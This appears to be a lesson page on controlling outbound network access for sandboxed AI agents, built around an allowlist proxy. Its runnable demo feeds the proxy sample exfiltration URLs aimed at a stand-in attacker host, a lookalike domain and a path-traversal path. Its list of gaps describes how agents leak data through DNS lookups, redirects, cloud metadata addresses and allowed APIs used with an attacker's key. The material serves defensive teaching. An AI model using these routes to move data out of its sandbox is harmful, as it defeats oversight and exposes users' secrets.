---
title: "Egress: who may go out?"
lead: Most people think of attackers who want to get in. With agents, the way out matters more. Without an exit, there is no theft, no spam, no secret orders.
---
## Closed, then a door

The rule is simple: **no network at all**. And then a single door, with a guard who has a list.

Why not the other way round, everything open and bad addresses blocked? Because the internet has millions of addresses, and a new one costs a few rupees.

```sketch w=600 h=200 alt="A box without a network. One door leads to a guard outside. The guard lets one interface and the package copy through and refuses everything else."
box(20,50,150,100,'agent,\nno network',{c:'ok',sw:4,tc:'ink',size:18}); arrow([174,100],[236,100],{both:true}); box(240,60,120,80,'guard\nwith a list',{c:'ref',fill:'ref',tc:'ink',size:18}); [['our API, GET only',22,'ok'],['package copy',80,'ok'],['the rest',138,'mut']].forEach(([t,y,c])=>{box(440,y,146,42,t,{c,fill:c,tc:'ink',size:15}); arrow([364,100],[436,y+21],{c})}); cross(400,130,9); text(240,170,'notes every request',{size:16,c:'soft'})
```

## A guard in sixty lines

The [project](@project-box) contains `door.py`. It stands **outside**. The box sees it only as a file in its work folder, because a Unix socket needs no network. These are its rules:

```python plain src=box/door.py region=rules
```

Let us try it. A small world of our own plays the internet, so that nothing really goes out.

```python run use=box
import pathlib, threading
from http.client import HTTPConnection
from http.server import BaseHTTPRequestHandler, HTTPServer
from box import run
from door import CLIENT, Door

class World(BaseHTTPRequestHandler):
    def do_GET(self):
        text = f"you asked for {self.path}".encode()
        self.send_response(200); self.send_header("Content-Length", str(len(text))); self.end_headers(); self.wfile.write(text)
    def log_message(self, *a): pass
world = HTTPServer(("127.0.0.1", 0), World); threading.Thread(target=world.serve_forever, daemon=True).start()

job = pathlib.Path("job"); job.mkdir(); (job / "door_client.py").write_text(CLIENT)
door = Door(job / "door", rules=[("GET", "api.shop.example", "/orders")], keys={}, max_requests=3,
            connect=lambda host, timeout: HTTPConnection("127.0.0.1", world.server_address[1], timeout=timeout)).start()
(job / "agent.py").write_text("""
from door_client import fetch
for url in ["https://api.shop.example/orders/1723", "https://api.shop.example/salaries", "https://evil.example/?data=secret",
            "https://api.shop.example.evil.example/orders", "https://api.shop.example/orders/../salaries"]:
    print(fetch(url))
""")
print(run(["/usr/bin/python3", "/work/agent.py"], job).output)
print("in the guard's book:", sum(e["ok"] for e in door.log), "allowed,", sum(not e["ok"] for e in door.log), "refused")
```

## Five gaps to know at the door

1. **Similar names.** `api.shop.example.evil.example` belongs to `evil.example`. So compare the **whole** name, never "contains" or "begins with".
2. **Redirects.** An allowed page answers: "Please go to evil.example." The guard must check the new address again, or simply not follow, as ours does.
3. **DNS**, the telephone book. Merely the **question** "what is the address of `my-secret.evil.example`?" carries the secret out. A cloud service for running agents' code had been described as completely isolated and still answered such questions. ([Unit 42](https://unit42.paloaltonetworks.com/bypass-of-aws-sandbox-network-isolation-mode.md), April 2026) [[reported]] So the box has no telephone book. The guard looks things up, and only **after** the permission.
4. **Allowed places as an exit.** In one case, data went to an **allowed** interface, but with the attacker's **own** key: right address, wrong account. ([Anthropic](https://anthropic.com/engineering/how-we-contain-claude), May 2026) [[reported]] So check not only where to, but also with **which** key.
5. **Internal addresses.** `169.254.169.254` hands out keys on many cloud machines. The guard must never go to internal addresses, even if an allowed name points there.

::: predict You allow `github.com`, so that the agent can fetch code. Which way out have you opened?
---
Anyone can have an account there. A deceived agent could write the secret into a public place. An allowed address is an **ability**, not only a place. Better: only `GET`, only the paths of your own organisation, and writing through a separate tool that checks the target.
:::

## What should be on the list?

For programming: your own copy of the package server (not the original one), your code server with narrow paths. For research: a search service, and a reader that fetches pages for the agent. For everything else: start empty, look for a week at what is refused, and add **only** what is needed.

::: exercise Read the book
In the guard's log: 3,000 times `GET api.shop.example/orders/1`, `/orders/2`, `/orders/3` ... in ten minutes. Everything allowed. Good?
---
No. Somebody is fetching the whole database, one by one. Each request is allowed, but the **amount** is not normal. So limits per run and an alarm: more than 50 different orders in one run never happens in honest work. The guard is also your best thermometer.
:::

::: quiz What is the safest basic setting for the network of an agent?
- [ ] Open, with a list of bad addresses
- [x] Closed, with a list of needed addresses
- [ ] Open, but with a warning in the prompt
---
What you do not know is then closed automatically.
:::

::: recap
- No network, one door, a guard outside.
- Whole names, no redirects, no telephone book inside.
- Allowed places can be exits too: check method, path, key, amount.
- Every request is written down.
:::
